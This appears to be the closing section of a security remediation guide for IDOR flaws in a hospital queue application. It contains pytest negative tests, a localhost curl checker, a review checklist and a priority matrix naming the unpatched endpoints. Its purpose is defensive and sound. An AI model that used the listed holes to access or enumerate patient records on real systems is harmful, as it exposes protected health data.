# tests/test_idor.py
import pytest
from fastapi.testclient import TestClient
from main import app

client = TestClient(app)

class TestIDOR:

    def test_queue_requires_authentication(self):
        """IDOR-01: Queue endpoint must reject unauthenticated requests."""
        response = client.get("/api/doctors/1/queue")
        assert response.status_code == 401, \
            f"Expected 401, got {response.status_code} — IDOR-01 confirmed!"

    def test_today_requires_authentication(self):
        """IDOR-02: Today's appointments must reject unauthenticated requests."""
        response = client.get("/api/doctors/1/appointments/today")
        assert response.status_code == 401, \
            f"Expected 401, got {response.status_code} — IDOR-02 confirmed!"

    def test_cancel_requires_ownership(self, patient_a_token, patient_b_appointment_id):
        """IDOR-03: Patient A cannot cancel Patient B's appointment."""
        response = client.post(
            f"/api/appointments/{patient_b_appointment_id}/cancel",
            headers={"Authorization": f"Bearer {patient_a_token}"}
        )
        assert response.status_code == 403, \
            f"Expected 403, got {response.status_code} — IDOR-03 confirmed!"

    def test_schedule_requires_ownership(self, doctor_a_token, doctor_b_id):
        """IDOR-04: Doctor A cannot modify Doctor B's schedule."""
        response = client.post(
            f"/api/doctors/{doctor_b_id}/schedule",
            headers={"Authorization": f"Bearer {doctor_a_token}"},
            json=[{"day_of_week": 0, "start_time": "09:00", "end_time": "17:00"}]
        )
        assert response.status_code == 403, \
            f"Expected 403, got {response.status_code} — IDOR-04 confirmed!"

    def test_patient_cannot_see_queue(self, patient_token):
        """Patients should not directly access provider queues."""
        response = client.get(
            "/api/doctors/1/queue",
            headers={"Authorization": f"Bearer {patient_token}"}
        )
        assert response.status_code == 403, \
            f"Expected 403, got {response.status_code}"
```

###

### **Quick Verification Script**

```
#!/bin/bash
# Quick IDOR check — run against local instance

BASE="http://localhost:8000"
RED='\033[0;31m'
GREEN='\033[0;32m'
NC='\033[0m'

check() {
  local desc="$1"
  local expected="$2"
  local actual=$(curl -s -o /dev/null -w "%{http_code}" "${@:3}")
  if [ "$actual" = "$expected" ]; then
    echo -e "${GREEN}[PASS]${NC} $desc (got $actual)"
  else
    echo -e "${RED}[FAIL]${NC} $desc — expected $expected, got $actual"
  fi
}

echo "=== IDOR Verification ==="

check "IDOR-01: queue no auth" "401" "${BASE}/api/doctors/1/queue"
check "IDOR-02: today no auth" "401" "${BASE}/api/doctors/1/appointments/today"
check "IDOR-04: schedule no auth" "401" -X POST "${BASE}/api/doctors/1/schedule" \
  -H "Content-Type: application/json" -d "[]"

echo "=== Done ==="
```

## **9\. IDOR Prevention Checklist**

Use this checklist during code review for every new endpoint added to the application.

### **Pre-Merge Code Review Checklist**

```
IDOR PREVENTION CODE REVIEW — Hospital Queue Management System
================================================================

Endpoint Being Reviewed: ______________________________
File: ______________________________
Reviewer: ______________________________

TIER 1 — AUTHENTICATION
[ ] Does the handler have `current_user: User = Depends(get_current_user)`
    or `Depends(require_role(...))` as a parameter?
[ ] Is there a documented reason if this endpoint is intentionally public?
[ ] Are there no code paths that bypass the Depends() injection?

TIER 2 — ROLE AUTHORIZATION
[ ] If this action is role-restricted, does `require_role(...)` enforce it?
[ ] Are the allowed roles the minimum necessary for this operation?
[ ] Is "admin" required for cross-user administrative actions?

TIER 3 — OWNERSHIP / OBJECT-LEVEL AUTHORIZATION
[ ] Does the endpoint accept any ID in the URL path or request body
    that references a resource (appointment_id, doctor_id, user_id, etc.)?
[ ] If YES: Is there an explicit ownership check comparing the resource's
    owner field against `current_user.id`?
[ ] Is the ownership check applied BEFORE any data mutation occurs?
[ ] Is there a role-based bypass for admin users that is explicitly justified?
[ ] Was the resource fetched from the database before the ownership
    check (not using client-provided value directly)?

FRONTEND (if applicable)
[ ] Are any IDs used for API calls derived from server responses
    (not localStorage or URL params)?
[ ] Does the frontend call backend 'me' endpoints for identity resolution
    rather than relying on locally stored user objects?
[ ] Are all security decisions (route access, feature visibility) validated
    server-side independently of client-side checks?

RESULT
[ ] APPROVED — All checks pass
[ ] REJECTED — Issues found:
    _________________________________________________
    _________________________________________________
```

###

### **Pattern Anti-Pattern Quick Reference**

| ❌ IDOR Anti-Pattern | ✅ Secure Alternative |
| :---- | :---- |
| def handler(id: int, db: DB): (no auth) | def handler(id: int, db: DB, user: User \= Depends(get\_current\_user)): |
| resource \= db.query(Model).filter(Model.id \== id).first() without ownership check | Add: if resource.owner\_id \!= current\_user.id: raise HTTPException(403, ...) |
| require\_role("doctor") without object-scope check | Add: if current\_user.role \== DOCTOR: check my\_doctor.id \== path\_doctor\_id |
| user.id from localStorage for API calls | Call GET /api/auth/me or similar backend endpoint |
| doctors.find(d \=\> d.user\_id \=== user.id) (frontend ID match) | Use GET /api/doctors/me/profile (backend resolution) |
| Returning all records: db.query(Model).all() | Filter to scope: db.query(Model).filter(Model.owner\_id \== current\_user.id).all() |

##

## **10\. Remediation Priority Matrix**

All IDOR findings are mapped to remediation actions sorted by impact and exploitability.

| ID | Endpoint | Severity | Effort | Action Required |
| :---- | :---- | :---- | :---- | :---- |
| IDOR-01 | GET /api/doctors/{id}/queue | 🔴 Critical | Low | Add Depends(get\_current\_user) \+ doctor ownership check |
| IDOR-02 | GET /api/doctors/{id}/appointments/today | 🔴 Critical | Low | Add Depends(get\_current\_user) \+ doctor ownership check |
| IDOR-03 | POST /api/appointments/{id}/cancel | 🔴 Critical | Low | Add ownership check matching check\_in endpoint pattern |
| IDOR-04a | POST /api/doctors/{id}/schedule | 🟠 High | Low | Add my\_doctor.id \== doctor\_id ownership check for doctor role |
| IDOR-04b | PUT /api/doctors/{id}/consultation-time | 🟠 High | Low | Same fix as IDOR-04a |
| IDOR-05 | DoctorDashboard.jsx client-side ID | 🟡 Medium | Medium | Add GET /api/doctors/me/profile backend endpoint \+ update frontend |

###

### **Code Change Summary (LOC estimate)**

| IDOR | Files Changed | Lines Added | Lines Removed |
| :---- | :---- | :---- | :---- |
| IDOR-01 | doctor\_routes.py | \~12 | 0 |
| IDOR-02 | doctor\_routes.py | \~10 | 0 |
| IDOR-03 | appointment\_routes.py | \~5 | 0 |
| IDOR-04 | doctor\_routes.py | \~14 | 0 |
| IDOR-05 | doctor\_routes.py (new endpoint) \+ DoctorDashboard.jsx | \~15 | \~5 |
| **Total** | **3 files** | **\~56** | **\~5** |

All IDOR fixes are additive — they only add authorization checks and do not change any data access logic. Risk of regression is low.

##

## **Appendix A: IDOR Vocabulary Reference**

| Term | Definition |
| :---- | :---- |
| **IDOR** | Insecure Direct Object Reference — accessing resources directly by ID without authorization check |
| **BOLA** | Broken Object Level Authorization — OWASP API Security Top 10 \#1 (same concept as IDOR for APIs) |
| **Ownership Check** | Verifying resource.owner\_id \== current\_user.id before returning/mutating a resource |
| **Role Gate** | Verifying current\_user.role is in the allowed set before executing an action |
| **Object Scope** | Limiting queries to only the objects a user is authorized to see (e.g., WHERE patient\_id \= :me) |
| **Enumeration** | Incrementally guessing sequential IDs (1, 2, 3...) to discover and access unauthorized resources |
| **Horizontal IDOR** | A user accesses another user's data at the same privilege level (e.g., patient → patient) |
| **Vertical IDOR** | A user accesses data at a higher privilege level (e.g., patient → admin data) |
| **PHI** | Protected Health Information — HIPAA-regulated patient data (names, diagnoses, appointment records) |

##

## **Appendix B: Related Security Findings Cross-Reference**

| This Guide | security-analysis-report.md | Description |
| :---- | :---- | :---- |
| IDOR-01 | Finding \#5 | IDOR in Doctor Queue Access |
| IDOR-02 | Finding \#5 | IDOR in Today's Appointments Access |
| IDOR-03 | Finding \#7 | Missing Authorization on Cancel Appointment |
| IDOR-04 | Finding \#14 | Missing Authorization on Doctor Schedule Modification |
| IDOR-05 | Finding A6 | Doctor Identity via Client-Side User ID |

---

*This guide was generated through direct code-level analysis of the following files:*
backend/auth.py · backend/models.py · backend/schemas.py · backend/routes/doctor\_routes.py · backend/routes/appointment\_routes.py · backend/routes/admin\_routes.py · backend/routes/auth\_routes.py · frontend/src/pages/DoctorDashboard.jsx

*All code examples are derived from the actual application source — not hypothetical samples.*
